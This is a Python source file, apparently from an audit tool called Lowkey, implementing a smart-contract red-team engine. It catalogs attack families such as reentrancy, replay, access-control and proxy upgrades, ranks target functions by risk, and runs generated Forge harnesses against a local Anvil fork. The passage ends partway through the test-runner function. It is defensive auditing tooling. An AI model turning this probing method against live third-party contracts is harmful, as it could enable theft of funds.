"""
Lowkey adversarial red-team engine.

Mission:
    Do not declare findings from static patterns alone. Build and execute isolated
    local attack experiments, stop on a concrete break condition, and leave an
    auditable evidence trail.

Research profile:
    The attack-family taxonomy is informed by public Immunefi common-vulnerability
    guidance, Immunefi bug-fix reviews, Cyfrin/CodeHawks contest submissions, and
    Solodit's public finding taxonomy. These sources describe recurring classes,
    not a guarantee that every protocol can be attacked generically.

Safety boundary:
    This engine requires Lowkey to detect an Anvil RPC. It never sends transactions
    to an arbitrary production RPC through this command. Users can attack a fork
    by running Anvil locally and pointing Lowkey at that local node.
"""

from __future__ import annotations

import hashlib
import json
import os
import random
import re
import subprocess
import time
from dataclasses import dataclass, asdict
from pathlib import Path
from typing import Any
import sys

_MODULE_DIR = Path(__file__).resolve().parent
if str(_MODULE_DIR) not in sys.path:
    sys.path.insert(0, str(_MODULE_DIR))

try:
    from .abi_support import canonical_abi_type, sample_abi_inputs
    from .setup_reasoner import rank_setup_candidates
except ImportError:
    from abi_support import canonical_abi_type, sample_abi_inputs
    from setup_reasoner import rank_setup_candidates

try:
    from . import operation_safety
except ImportError:
    import operation_safety


try:
    from break_playbook import (
        FINDING_PATTERNS,
        backend_for_project,
        catalog_summary,
        family_names,
        language_label,
        patterns_for,
        native_probe_commands,
    )
except ImportError:
    FINDING_PATTERNS = ()
    def backend_for_project(info):
        return "generic"
    def catalog_summary(project=None):
        return {"total_patterns": 0, "relevant_patterns": [], "families": []}
    def family_names(patterns):
        return []
    def language_label(info):
        return "unknown"
    def patterns_for(*, project=None, function_name="", source_text=""):
        return []
    def native_probe_commands(info):
        return []


ATTACK_FAMILIES = {
    "reentrancy": {
        "title": "Reentrancy / callback abuse",
        "basis": "external calls, ETH transfer, token/NFT callbacks",
        "priority": 1,
    },
    "replay": {
        "title": "Replay / repeat-claim abuse",
        "basis": "claim, withdraw, redeem, release, payout and state-transition paths",
        "priority": 2,
    },
    "access": {
        "title": "Access-control bypass",
        "basis": "privileged operations callable by an untrusted actor",
        "priority": 3,
    },
    "accounting": {
        "title": "Accounting / value extraction",
        "basis": "asset conservation, duplicate payout, unexpected ETH movement",
        "priority": 4,
    },
    "boundary": {
        "title": "Boundary / input abuse",
        "basis": "zero, one, max integers, empty bytes/strings, false/zero addresses",
        "priority": 5,
    },
    "time": {
        "title": "Time / block-dependence",
        "basis": "timestamp, block number/hash, prevrandao and deadline assumptions",
        "priority": 6,
    },
    "upgrade": {
        "title": "Initialization / upgrade abuse",
        "basis": "initialize, proxy, admin, implementation, upgrade and setup paths",
        "priority": 7,
    },
    "callback": {
        "title": "External callback / return-value abuse",
        "basis": "arbitrary recipients, low-level calls and callback surfaces",
        "priority": 8,
    },
    "oracle": {
        "title": "Oracle / price manipulation",
        "basis": "staleness, manipulable spot prices, feed assumptions and price-dependent accounting",
        "priority": 10,
    },
    "economic": {
        "title": "Economic / flash-loan-shaped abuse",
        "basis": "temporary capital, invariant breaks across pools, fees, rewards and collateral",
        "priority": 11,
    },
    "erc20": {
        "title": "Non-standard token integration abuse",
        "basis": "fee-on-transfer, rebasing, false-returning, callback and allowance assumptions",
        "priority": 12,
    },
    "proxy": {
        "title": "Proxy / implementation / storage abuse",
        "basis": "delegatecall context, initialization, upgrade authority and storage assumptions",
        "priority": 13,
    },
    "storage": {
        "title": "Storage corruption / invariant drift",
        "basis": "state-slot assumptions, packed storage, mappings and cross-contract state",
        "priority": 14,
    },
    "signature": {
        "title": "Signature / nonce / authorization replay",
        "basis": "permit/execute/meta-tx style surfaces and replayable calldata",
        "priority": 9,
    },
    "dos": {
        "title": "Denial-of-service / griefing",
        "basis": "repeated execution, pathological inputs and lockup surfaces",
        "priority": 10,
    },
}

SENSITIVE_RE = re.compile(
    r"(?i)(^|_)(owner|admin|upgrade|implementation|initialize|init|"
    r"pause|unpause|set|configure|config|grant|revoke|renounce|"
    r"rescue|sweep|emergency|withdraw|claim|redeem|release|unlock|"
    r"payout|collect|harvest|mint|burn|execute|delegate|oracle|"
    r"price|fee|limit|guardian)(_|$)"
)

CLAIM_RE = re.compile(
    r"(?i)(withdraw|claim|redeem|release|unlock|payout|collect|harvest|"
    r"refund|rescue|sweep|emergency|execute)"
)

UPGRADE_RE = re.compile(
    r"(?i)(initialize|upgrade|implementation|admin|beacon|proxy|"
    r"proxiable|setimplementation|upgradeToAndCall)"
)

TIME_RE = re.compile(r"(?i)(timestamp|deadline|expiry|expiration|epoch|blocknumber|random|seed)")

SIGNATURE_RE = re.compile(
    r"(?i)(permit|signature|sig|execute|meta|nonce|authorization|auth)"
)

CALLBACK_RE = re.compile(r"(?i)(callback|hook|receiver|fallback|receive|on[A-Z])")
PRIVILEGED_RE = re.compile(
    r"(?i)(owner|admin|guardian|pause|unpause|upgrade|initialize|grant|revoke|"
    r"renounce|setOwner|transferOwnership|acceptOwnership|rescue|sweep|"
    r"emergency|configure|set[A-Za-z]+|upgradeToAndCall|proxiable|"
    r"withdraw|claim|redeem|release|unlock|payout|collect|harvest)"
)
SETUP_RE = re.compile(r"(?i)^(deposit(?:For)?|seed|fund|topUp|top_up|stake(?:For)?|credit|supply(?:For)?|provide(?:Liquidity)?|addLiquidity|mint(?:Shares)?|wrap|lock|contribute|subscribe|join|openPosition|createPosition|enter)$")
ABI_ADDRESS_SENTINEL = "0x" + "aa" * 20


@dataclass
class Target:
    contract: str
    address: str
    artifact: str | None = None
    source: str = "current target"


@dataclass
class AttackResult:
    family: str
    contract: str
    address: str
    function: str | None
    status: str
    summary: str
    evidence_path: str | None = None
    break_condition: bool = False
    detail: dict[str, Any] | None = None

    def __post_init__(self) -> None:
        self.detail = dict(self.detail or {})
        fallback_codes = {
            "BLOCKED": "blocked_unclassified",
            "LAB_ISSUE": "lab_issue_unclassified",
            "TIMEOUT": "execution_timeout",
        }
        if self.status in fallback_codes:
            self.detail.setdefault("reason_code", fallback_codes[self.status])


def _refusal_payload(
    target: Target,
    family: str | None,
    reason: str,
    detail: str,
    function: str | None = None,
) -> dict[str, Any]:
    """Return the versioned prompt's canonical machine-readable Refusal shape."""
    import shlex

    command = "lk break"
    if function:
        command += " --function " + shlex.quote(function)
    if family:
        command += " --family " + shlex.quote(family)
    return {
        "target": str(target.address),
        "family": family,
        "reason": reason,
        "detail": str(detail),
        "minimal_cmd": command,
        "backend": None,
    }


def _slug(value: str) -> str:
    safe = re.sub(r"[^A-Za-z0-9_]+", "_", str(value or "target"))
    safe = safe.strip("_") or "target"
    return safe[:100]


def _root(host) -> Path:
    return Path(host.audit_context.foundry_project_root()).expanduser().resolve()


def _effective_source_languages(root: Path, detected: dict[str, Any]) -> dict[str, int]:
    """Count first-party source languages while excluding generated/dependency trees."""
    counts: dict[str, int] = {}
    excluded = {".git", ".audit", "out", "build", "cache", "node_modules", "lib", "script", "scripts", "test", "tests", "mock", "mocks", "fixtures"}
    extensions = {
        ".sol": "solidity",
        ".vy": "vyper",
        ".cairo": "cairo",
        ".move": "move",
        ".rs": "rust",
        ".huff": "huff",
        ".yul": "yul",
    }
    try:
        for path in root.rglob("*"):
            if not path.is_file() or any(part in excluded for part in path.relative_to(root).parts[:-1]):
                continue
            language = extensions.get(path.suffix.lower())
            if language:
                counts[language] = counts.get(language, 0) + 1
    except OSError:
        pass
    return counts or {
        str(key): int(value)
        for key, value in ((detected.get("languages") or {}) if isinstance(detected.get("languages"), dict) else {}).items()
    }


def _project_break_context(host) -> dict[str, Any]:
    """Detect the active project/workspace and derive its breaker backend."""
    root = _root(host)
    try:
        from project_detection import detect_project
        info = detect_project(root)
    except Exception as exc:
        info = {
            "root": str(root),
            "kind": "unknown",
            "backend": "generic",
            "stacks": [],
            "languages": {},
            "native": {},
            "detection_error": str(exc),
        }
    info.setdefault("root", str(root))
    info["effective_languages"] = _effective_source_languages(root, info)
    info["break_backend"] = backend_for_project(info)
    info["break_catalog"] = catalog_summary(info)
    return info


def _language_features(root: Path, info: dict[str, Any]) -> list[str]:
    """Collect language-specific source cues without assuming Solidity syntax."""
    features: list[str] = []
    languages = set(str(x).lower() for x in (info.get("languages") or {}).keys())
    if "vyper" in languages:
        patterns = {
            "@external": "external entry points",
            "@internal": "internal entry points",
            "@view": "view functions",
            "@pure": "pure functions",
            "@nonreentrant": "reentrancy guard",
            "raw_call": "raw_call external interaction",
            "extcall": "extcall external interaction",
            "send(": "native ETH send",
            "raw_log": "low-level event logging",
        }
        for path in root.rglob("*.vy"):
            try:
                text = path.read_text(encoding="utf-8", errors="ignore")
            except OSError:
                continue
            for needle, label in patterns.items():
                if needle in text and label not in features:
                    features.append(label)
            if len(features) >= 12:
                break
    if "cairo" in languages:
        features.append("Cairo entrypoints/storage are language-native; use Starknet tooling")
    if "move" in languages:
        features.append("Move entry functions/resources are language-native; use chain-native tests")
    if "rust" in languages and any("anchor" in str(x).lower() for x in (info.get("stacks") or [])):
        features.append("Anchor program instructions/accounts are language-native; use local-validator tests")
    return features


def _break_root(host) -> Path:
    path = _root(host) / ".audit" / "break"
    path.mkdir(parents=True, exist_ok=True)
    return path


def _runs_root(host) -> Path:
    path = _break_root(host) / "runs"
    path.mkdir(parents=True, exist_ok=True)
    return path


def _write_json(host, name: str, payload: dict[str, Any]) -> Path:
    stamp = time.strftime("%Y%m%d_%H%M%S")
    digest = hashlib.sha1(
        json.dumps(payload, sort_keys=True, default=str).encode("utf-8")
    ).hexdigest()[:10]
    path = _runs_root(host) / f"{stamp}_{_slug(name)}_{digest}.json"
    path.write_text(json.dumps(payload, indent=2, default=str) + "\n", encoding="utf-8")
    return path


def _emit(host, event: str, summary: str, data: dict[str, Any] | None = None):
    try:
        host.audit_context.emit(
            event,
            _root(host),
            tool="break",
            status="completed",
            summary=summary,
            data=data or {},
        )
    except Exception:
        pass


def _write_campaign_report(
    host,
    *,
    mode: str,
    rounds: int,
    targets: list[Target],
    results: list[AttackResult],
    termination: str,
    message: str,
    terminal_result: AttackResult | None = None,
) -> Path:
    """Persist the campaign envelope on every terminal path, including early breaks."""
    summary = {
        "mode": mode,
        "rounds": rounds,
        "targets": [asdict(item) for item in targets],
        "results": [asdict(item) for item in results],
        "started_at": time.time(),
        "termination": termination,
    }
    if terminal_result is not None:
        summary["terminal_result"] = asdict(terminal_result)
    report = _write_json(host, "campaign", summary)
    _emit(host, "break-campaign", message, summary)
    return report


def _require_anvil(host, config) -> str:
    info = host.anvil_rpc_info(config)
    if not info:
        raise RuntimeError(
            "lk break is local-red-team mode and requires a detected Anvil node. "
            "Start 'anvil' or run 'lk fork <RPC>' first."
        )
    rpc = info.get("url") or host.effective_rpc(config)
    if not rpc:
        raise RuntimeError("Anvil was detected but no RPC URL is available.")
    return str(rpc)


def _is_state_changing(fn: dict[str, Any]) -> bool:
    return str(fn.get("stateMutability") or "").lower() not in {"view", "pure"}


def _function_name(signature: str) -> str:
    return str(signature).split("(", 1)[0]


def _function_matches(fn: dict[str, Any], query: str) -> bool:
    name = str(fn.get("name") or "")
    signature = str(query or "")
    if "(" in signature:
        return _format_signature(fn) == signature
    return name.lower() == signature.lower()


def _format_signature(fn: dict[str, Any], host=None) -> str:
    inputs = fn.get("inputs") or []
    try:
        types = ",".join(canonical_abi_type(item) for item in inputs)
    except Exception:
        if host is not None:
            try:
                return host.format_signature(fn)
            except Exception:
                pass
        types = ",".join(str(item.get("type") or "") for item in inputs)
    return f"{fn.get('name') or 'unknown'}({types})"


def _abi_for(host, config, address: str):
    probe_cfg = dict(config)
    probe_cfg["target"] = address
    try:
        abi = host.load_abi(address, probe_cfg)
    except Exception:
        abi = None
    return abi or []


def _target_from_config(host, config) -> list[Target]:
    result: list[Target] = []
    seen: set[str] = set()

    current = config.get("target")
    current_contract = config.get("target_contract") or "Target"
    if host.is_address(current):
        artifact = (config.get("abi_paths") or {}).get(current)
        result.append(Target(str(current_contract), current, artifact, "current target"))
        seen.add(str(current).lower())

    def add(contract, address, artifact=None, source="saved target"):
        if not host.is_address(address):
            return
        key = str(address).lower()
        if key in seen:
            return
        seen.add(key)
        result.append(Target(str(contract or "Target"), str(address), artifact, source))

    for key, entry in (config.get("targets") or {}).items():
        if isinstance(entry, dict):
            add(
                entry.get("contract") or entry.get("name") or key,
                entry.get("address"),
                entry.get("artifact"),
                "saved target",
            )
        elif host.is_address(entry):
            add(key, entry, None, "saved target")

    # Live deployments are the authoritative project-system inventory.
    try:
        system = getattr(host, "system_model", None)
        if system is not None:
            manifest, _ = system.refresh_manifest(
                _root(host),
                rpc=host.effective_rpc(config),
                config=config,
                reason="lk break target discovery",
            )
            for item in manifest.get("deployments") or []:
                if isinstance(item, dict) and item.get("live"):
                    add(
                        item.get("contract"),
                        item.get("address"),
                        item.get("artifact"),
                        "system deployment",
                    )
            # Historical audit evidence is deliberately not a deployment inventory.
            # Only deployments with live runtime code belong in --system scope.
    except Exception:
        pass

    return result


def _discover_functions(host, config, target: Target) -> list[dict[str, Any]]:
    probe_cfg = dict(config)
    probe_cfg["target"] = target.address
    if target.artifact:
        probe_cfg.setdefault("abi_paths", {})
        probe_cfg["abi_paths"] = dict(probe_cfg["abi_paths"])
        probe_cfg["abi_paths"][target.address] = target.artifact
    abi = _abi_for(host, probe_cfg, target.address)
    functions = [fn for fn in abi if isinstance(fn, dict) and fn.get("type") == "function"]

    # receive()/fallback() are real EVM entry points but are not ordinary ABI
    # functions. Include source-identified entries so these payable surfaces
    # are not silently omitted from local attack exploration.
    project_info = _project_break_context(host)
    # Resolve the target's compilation source once. Some verified deployment
    # contexts have an ABI but no artifact path in Lowkey's target registry;
    # in that case, use the uniquely target-scoped source file as the fallback.
    contract_source = _source_function_body(project_info, "__contract_source__", target)
    for special in ("receive", "fallback"):
        body = _source_function_body(project_info, special, target)
        if not body:
            body = _special_entry_source(contract_source, special)
        if not body:
            continue
        header = re.search(
            r"\b" + re.escape(special) + r"\s*\([^{};]*\)(?P<header>[^{};]*)\{",
            body,
        )
        if not header:
            continue
        mutability = "payable" if re.search(r"\bpayable\b", header.group("header")) else "nonpayable"
        functions.append({
            "type": "function",
            "name": special,
            "inputs": [],
            "outputs": [],
            "stateMutability": mutability,
            "_lowkey_special_entry": True,
        })
    return functions


def _score_function(fn: dict[str, Any]) -> tuple[int, str]:
    name = str(fn.get("name") or "")
    signature = _format_signature(fn)
    score = 100
    if CLAIM_RE.search(name):
        score -= 45
    if SENSITIVE_RE.search(name):
        score -= 30
    if UPGRADE_RE.search(name):
        score -= 30
    if CALLBACK_RE.search(name):
        score -= 10
    if SIGNATURE_RE.search(name):
        score -= 10
    if TIME_RE.search(name):
        score -= 8
    if str(fn.get("stateMutability") or "") in {"view", "pure"}:
        score += 100
    return score, signature


def _ordered_functions(functions: list[dict[str, Any]]) -> list[dict[str, Any]]:
    unique = {}
    for fn in functions:
        unique[_format_signature(fn)] = fn
    return sorted(unique.values(), key=_score_function)


def _parse_args(args: list[str]):
    opts = {
        "function": None,
        "family": None,
        "proxy_address": None,
        "pattern": None,
        "catalog": False,
        "system": False,
        "auto": False,
        "until_found": False,
        "max_rounds": 1,
        "fund_target": None,
        "depth": 3,
        "seed": 1337,
        "quiet": False,
        "explain": None,
        "control_manifest": None,
    }
    positionals = []
    i = 0
    while i < len(args):
        item = str(args[i])
        low = item.lower()
        if low in {"--help", "-h", "--h", "help"}:
            opts["help"] = True
            i += 1
            continue
        if low in {"--system", "system"}:
            opts["system"] = True
            i += 1
            continue
        if low in {"--auto"}:
            opts["auto"] = True
            i += 1
            continue
        if low in {"--until-found", "--indefinite", "-u"}:
            opts["until_found"] = True
            i += 1
            continue
        if low in {"--function", "--fn"}:
            if i + 1 >= len(args):
                raise ValueError(f"{item} needs a function name/signature.")
            opts["function"] = str(args[i + 1])
            i += 2
            continue
        if low == "--proxy-address":
            if i + 1 >= len(args):
                raise ValueError("--proxy-address needs the proxy address controlled by the selected ProxyAdmin target.")
            address = str(args[i + 1]).strip()
            if not re.fullmatch(r"0x[0-9a-fA-F]{40}", address):
                raise ValueError("--proxy-address must be a 20-byte hexadecimal address.")
            opts["proxy_address"] = address.lower()
            i += 2
            continue
        if low in {"--catalog", "--patterns"}:
            opts["catalog"] = True
            i += 1
            continue
        if low in {"--pattern", "--finding"}:
            if i + 1 >= len(args):
                raise ValueError(f"{item} needs a finding-pattern id.")
            opts["pattern"] = str(args[i + 1]).upper()
            i += 2
            continue
        if low == "--family":
            if i + 1 >= len(args):
                raise ValueError("--family needs a family name.")
            opts["family"] = str(args[i + 1]).lower()
            i += 2
            continue
        if low in {"--rounds", "--iterations", "--max-rounds"}:
            if i + 1 >= len(args):
                raise ValueError(f"{item} needs a number.")
            opts["max_rounds"] = max(1, int(args[i + 1]))
            i += 2
            continue
        if low == "--fund-target":
            if i + 1 >= len(args):
                raise ValueError("--fund-target needs an amount such as 10ether.")
            opts["fund_target"] = str(args[i + 1])
            i += 2
            continue
        if low == "--depth":
            if i + 1 >= len(args):
                raise ValueError("--depth needs a number.")
            opts["depth"] = max(1, min(10, int(args[i + 1])))
            i += 2
            continue
        if low == "--seed":
            if i + 1 >= len(args):
                raise ValueError("--seed needs an integer.")
            opts["seed"] = int(args[i + 1])
            i += 2
            continue
        if low in {"--explain", "--evidence"}:
            # No path means "explain the newest break evidence".
            if i + 1 >= len(args) or str(args[i + 1]).startswith("-"):
                opts["explain"] = "latest"
                i += 1
            else:
                opts["explain"] = str(args[i + 1])
                i += 2
            continue
        if low == "--control-manifest":
            if i + 1 >= len(args):
                raise ValueError("--control-manifest needs a JSON manifest path.")
            opts["control_manifest"] = str(args[i + 1])
            i += 2
            continue
        if low == "--quiet":
            opts["quiet"] = True
            i += 1
            continue
        if item.startswith("-"):
            raise ValueError(f"Unknown lk break option: {item}")
        positionals.append(item)
        i += 1

    if opts["function"] is None and positionals:
        # Friendly shorthand: lk break withdraw
        opts["function"] = positionals[0]
    if opts["family"] is None and len(positionals) > 1:
        opts["family"] = positionals[1].lower()
    if opts["proxy_address"] and opts["family"] != "proxy":
        raise ValueError("--proxy-address can only be used with --family proxy.")
    return opts


def help_text() -> str:
    return """LOWKEY HELP  •  lk break
========================================================================
What it does: Runs local adversarial experiments whose sole mission is to
              make the selected contract/system violate a concrete property.
              A static warning is never treated as a break.

WHEN TO USE
  Use it after lk lab / lk audit when you want Lowkey to attack assumptions
  instead of merely listing them.

USAGE
  lk break
  lk break <function>
  lk break --function '<signature>'
  lk break --family reentrancy
  lk break --pattern REENT-001
  lk break --system
  lk break --until-found
  lk break --function withdraw --until-found
  lk break --system --until-found

ATTACK FAMILIES
  reentrancy    callbacks, recipient contracts, nested calls
  replay        repeated claim/withdraw/redeem/release execution
  access        untrusted caller against privileged-looking functions
  accounting    ETH conservation and unexpected value extraction
  boundary      zero/one/max and empty/malformed edge inputs
  time          timestamp/block/deadline sensitivity
  upgrade       initializer/admin/implementation paths
  callback      hostile external-call behavior and return handling
  signature     permit/meta-tx/nonce/replay-shaped surfaces
  dos           repeated/pathological execution and griefing probes
  oracle        oracle/price dependency probes
  economic      economic and flash-loan-shaped probes
  erc20         non-standard token assumption probes
  proxy         unprivileged UUPS and ProxyAdmin upgrade-route probes
  storage       storage/invariant probes

MODES
  --pattern ID  Attack using the family mapped from a recurring finding pattern.
                IDs come from Lowkey's cross-language public-finding playbook.
  --catalog      Print the public-finding logic catalog and exit.
  --system      Attack the active/saved targets and live deployments in this project.
  --until-found Continue rounds until a concrete break condition is reached
                or you stop the process with Ctrl-C.
  --rounds N    Bound the number of rounds when not using --until-found.
  --depth N     Maximum reentrant callback depth for the local harness.
  --fund-target 10ether
                Fund the target only inside the disposable Forge fork.
                This is useful for withdrawal/reserve experiments.
  --proxy-address ADDRESS  For a ProxyAdmin target, specify the proxy whose
                    EIP-1967 implementation slot and delegated route are checked.
                    Select the ProxyAdmin as the Lowkey target and pass --function
                    upgrade (v4) or upgradeAndCall (v4/v5).
  --control-manifest FILE  Require a matched sequential-control run before any
                    candidate BREAK is accepted. The manifest must name the
                    same target_address, function, family and same_calls_id.
  --explain [file|latest]  Explain JSON evidence in auditor-friendly language.
                    With no file, Lowkey explains the newest break evidence.
                    This reads evidence only; it does not rerun the attack.

SAFETY
  lk break requires a detected Anvil node. It does not send production
  transactions. The engine executes generated Forge experiments against the
  local node state and keeps experiments isolated with Forge fork snapshots.
  A candidate BREAK is downgraded to OBSERVED unless --control-manifest passes.

OUTPUT
  WHAT / ATTACK / RESULT / BREAK CONDITION / EVIDENCE
  A concrete break stops --until-found immediately and is recorded under
  .audit/break/. Non-EVM projects are routed to their native test toolchain;
  Lowkey never pretends a generic EVM harness proves a Cairo/Move/Anchor bug.
"""


def _anvil_accounts(host, config) -> list[str]:
    try:
        info = host.anvil_rpc_info(config)
        accounts = info.get("accounts", []) if isinstance(info, dict) else []
        return [x for x in accounts if host.is_address(x)]
    except Exception:
        return []


def _sample_abi_value(ptype: str, mode: str, rng: random.Random, fallback: str) -> str:
    """Choose a conservative scalar ABI sample or refuse unsupported types."""
    kind = str(ptype or "").lower().strip()
    if kind == "address":
        return "0x0000000000000000000000000000000000000000" if mode == "zero" else fallback
    if kind == "bool":
        return "false" if mode == "zero" else "true"
    if kind.startswith("uint"):
        match = re.fullmatch(r"uint(8|16|24|32|40|48|56|64|72|80|88|96|104|112|120|128|136|144|152|160|168|176|184|192|200|208|216|224|232|240|248|256)?", kind)
        if not match: raise ValueError(f"unsupported ABI integer type '{ptype}'")
        bits = int(match.group(1) or "256")
        if mode == "zero": return "0"
        if mode == "max": return str((1 << bits) - 1)
        if mode == "one": return "1"
        return str(rng.choice([0, 1, 2, 10]))
    if kind.startswith("int"):
        match = re.fullmatch(r"int(8|16|24|32|40|48|56|64|72|80|88|96|104|112|120|128|136|144|152|160|168|176|184|192|200|208|216|224|232|240|248|256)?", kind)
        if not match: raise ValueError(f"unsupported ABI integer type '{ptype}'")
        bits = int(match.group(1) or "256")
        if mode == "zero": return "0"
        if mode == "max": return str((1 << (bits - 1)) - 1)
        if mode == "one": return "1"
        return str(rng.choice([-1, 0, 1, 2]))
    if kind == "bytes": return "0x" if mode == "zero" else "0x01"
    if re.fullmatch(r"bytes([1-9]|[12][0-9]|3[0-2])", kind):
        width = int(kind[5:])
        return "0x" + (("00" if mode == "zero" else "01") * width)
    if kind == "string": return "" if mode == "zero" else "lowkey"
    raise ValueError(f"unsupported ABI type '{ptype}'")


def _array_abi_type(ptype: str):
    """Return (element type, fixed length or None) for a supported one-dimensional array."""
    match = re.fullmatch(r"(.+)\[([0-9]*)\]", str(ptype or "").lower().strip())
    if not match: return None
    element_type, length = match.groups()
    if "[" in element_type or "]" in element_type or element_type.startswith("tuple"):
        raise ValueError(f"nested/tuple ABI array '{ptype}' requires a protocol-specific generator")
    if element_type in {"bytes", "string"}:
        raise ValueError(f"dynamic bytes/string arrays '{ptype}' require a specialized generator")
    if length and int(length) > 64:
        raise ValueError(f"fixed ABI array '{ptype}' exceeds the generic 64-element safety limit")
    return element_type, (int(length) if length else None)


def _make_value(
    host, fn: dict[str, Any], rng: random.Random, mode: str, config=None,
    fallback_address: str | None = None,
) -> list[str]:
    """Generate deterministic recursive ABI values for the target's actual input shape."""
    if fallback_address is None:
        accounts = _anvil_accounts(host, config or {})
        fallback_address = accounts[1] if mode == "one" and len(accounts) > 1 else (
            accounts[0] if accounts else "0x" + "11" * 20
        )
    return sample_abi_inputs(
        fn.get("inputs") or [], mode, rng=rng, fallback_address=fallback_address
    )


def _parse_array_samples(raw_value: str, expected_length: int | None = None) -> list[str]:
    raw = str(raw_value or "").strip()
    if not (raw.startswith("[") and raw.endswith("]")):
        raise ValueError(f"array sample '{raw_value}' is not in Lowkey's [value,...] form")
    inner = raw[1:-1].strip()
    values = [] if not inner else [part.strip() for part in inner.split(",")]
    if any(not value or value.startswith("[") or value.endswith("]") for value in values):
        raise ValueError("nested or empty array elements require a protocol-specific generator")
    if expected_length is not None and len(values) != expected_length:
        raise ValueError(f"fixed array requires exactly {expected_length} values; received {len(values)}")
    return values


def _setup_argument_samples(
    params: list[dict[str, Any]],
    fallback_address: str = "0x" + "11" * 20,
) -> list[str]:
    """Generate stable setup arguments for any supported recursive ABI shape."""
    return sample_abi_inputs(
        params, "one", rng=random.Random(1337), fallback_address=fallback_address
    )


def _solidity_argument_declarations(params, values, prefix, address_expression="address(ATTACKER)", uint_expression="1"):
    """Materialize one-dimensional arrays as Solidity memory variables."""
    declarations = []
    expressions = []
    if len(params) != len(values):
        raise ValueError("ABI sample count does not match function input count")
    for index, (item, raw) in enumerate(zip(params, values)):
        ptype = str(item.get("type") or "").lower().strip()
        array = _array_abi_type(ptype)
        if array:
            base, fixed = array
            entries = _parse_array_samples(str(raw), fixed)
            variable = f"{prefix}Arg{index}"
            if fixed is None:
                declarations.append(f"{base}[] memory {variable} = new {base}[]({len(entries)});")
            else:
                declarations.append(f"{base}[{fixed}] memory {variable};")
            for position, entry in enumerate(entries):
                expression = address_expression if base == "address" else (
                    uint_expression if base.startswith("uint") and uint_expression != "1"
                    else _basic_solidity_expr(base, entry)
                )
                declarations.append(f"{variable}[{position}] = {expression};")
            expressions.append(variable)
        elif ptype == "address":
            expressions.append(address_expression)
        elif ptype.startswith("uint") and uint_expression != "1":
            expressions.append(uint_expression)
        else:
            expressions.append(_basic_solidity_expr(ptype, str(raw)))
    return "\n".join("        " + line for line in declarations), expressions


def _encode_call(host, config, target: Target, fn: dict[str, Any], values: list[str]):
    signature = _format_signature(fn, host)
    probe_cfg = dict(config)
    probe_cfg["target"] = target.address
    if target.artifact:
        probe_cfg.setdefault("abi_paths", {})
        probe_cfg["abi_paths"] = dict(probe_cfg["abi_paths"])
        probe_cfg["abi_paths"][target.address] = target.artifact
    try:
        _, calldata = host.encode_target_call(probe_cfg, signature, values)
    except Exception as error:
        return None, str(error)
    if isinstance(calldata, bytes):
        encoded = calldata.hex()
    elif isinstance(calldata, str):
        encoded = calldata.strip()
        if encoded.startswith(("0x", "0X")):
            encoded = encoded[2:]
    else:
        return None, f"ABI encoder returned unsupported calldata type: {type(calldata).__name__}"
    if not encoded or len(encoded) < 8 or len(encoded) % 2 or not re.fullmatch(r"[0-9a-fA-F]+", encoded):
        return None, "ABI encoder returned malformed calldata; expected an even-length hex payload with a 4-byte selector"
    return "0x" + encoded.lower(), None


def _solidity_amount_literal(value: str) -> str:
    """Normalize Lowkey's compact amount syntax into a Solidity amount literal."""
    raw = str(value or "").strip()
    match = re.fullmatch(
        r"([0-9]+(?:\.[0-9]+)?)\s*(wei|gwei|szabo|finney|ether)",
        raw,
        flags=re.I,
    )
    if not match:
        raise ValueError(
            "Invalid --fund-target amount. Use a numeric Solidity unit such as "
            "1ether, 10ether, 500gwei, or 1000000wei."
        )
    number, unit = match.groups()
    return f"{number} {unit.lower()}"

def _payable_value(fn: dict[str, Any], opts, mode="normal") -> str:
    if str(fn.get("stateMutability") or "").lower() != "payable":
        return "0"
    if mode == "zero":
        return "0"
    # Solidity requires a separator: "1 wei" is valid; "1wei" is not.
    # Cast accepts the same quantity string when sending local transactions.
    if mode == "small":
        return "1 wei"
    if opts.get("fund_target"):
        # Keep call value separate from optional target reserve funding.
        return "1 wei"
    return "1 wei"


def _evm_runner(project_info: dict[str, Any], root: Path) -> str:
    """Select an execution runner instead of equating EVM with Foundry."""
    stacks = {str(x).lower() for x in (project_info.get("stacks") or [])}
    manifests = project_info.get("manifests") or {}
    native = project_info.get("native") or {}
    if "foundry" in stacks and native.get("forge"):
        return "foundry"
    if "hardhat" in stacks and native.get("hardhat"):
        return "hardhat"
    if "vyper" in stacks:
        # A Vyper project may be driven by pytest/Boa/Titanoboa/Ape rather than Foundry.
        if native.get("pytest") or native.get("boa") or native.get("ape"):
            return "vyper-native"
        if native.get("forge") and manifests.get("foundry"):
            return "foundry"
        return "vyper-native"
    return "evm-native"


def _forge_run(host, config, source_path: str, rpc: str, project_info: dict[str, Any] | None = None):
    root = _root(host)
    project_info = project_info or {}
    if _evm_runner(project_info, root) != "foundry":
        raise RuntimeError(
            "This EVM project is not configured for a Forge breaker. "
            "Lowkey routed it to its native runner instead of inventing a Forge project."
        )
    forge = host.tool_path("forge") if hasattr(host, "tool_path") else "forge"
    if not forge:
        raise RuntimeError("forge was not found on PATH.")
    try:
        match_path = Path(source_path).resolve().relative_to(root).as_posix()
    except ValueError:
        match_path = Path(source_path).as_posix()

    # Forge's --match-path is evaluated against project-relative paths. Passing
    # the absolute temporary harness path can make Forge execute zero tests,
    # which then gets misclassified as a generic BLOCKED result.
    cmd = [
        forge,
        "test",
        "--match-path",
        match_path,
        "--fork-url",
        rpc,
        "-vvv",
    ]
    try:
        completed = subprocess.run(
            cmd,
            cwd=str(root),
            capture_output=True,
            text=True,
            timeout=180,
            start_new_session=(os.name == "posix"),
        )
    except subprocess.TimeoutExpired as exc:
        stdout = exc.stdout or ""
        stderr = exc.stderr or ""
        timeout_message = (
            "LOWKEY_FORGE_TIMEOUT true\n"
            "Forge harness exceeded Lowkey's 180 second safety timeout; "
            "the probe was stopped and cannot support a security conclusion.\n"
        )
        completed = subprocess.CompletedProcess(
            cmd,
            124,
            stdout=stdout,
            stderr=(stderr + "\n" if stderr else "") + timeout_message,
        )

    # Generated adversarial harnesses can accumulate enough local observables to
    # trigger Solidity's legacy stack-depth limit. Retry only that compiler failure
    # through Foundry's IR pipeline; never alter the user's project config.
    output = (completed.stdout or "") + "\n" + (completed.stderr or "")
    if completed.returncode != 0 and "Stack too deep" in output:
        ir_cmd = [
            forge,
            "test",
            "--match-path",
            match_path,
            "--fork-url",
            rpc,
            "--via-ir",
            "--optimize",
            "-vvv",
        ]
        try:
            ir_completed = subprocess.run(
                ir_cmd,
                cwd=str(root),
                capture_output=True,
                text=True,
                timeout=180,
                start_new_session=(os.name == "posix"),
            )
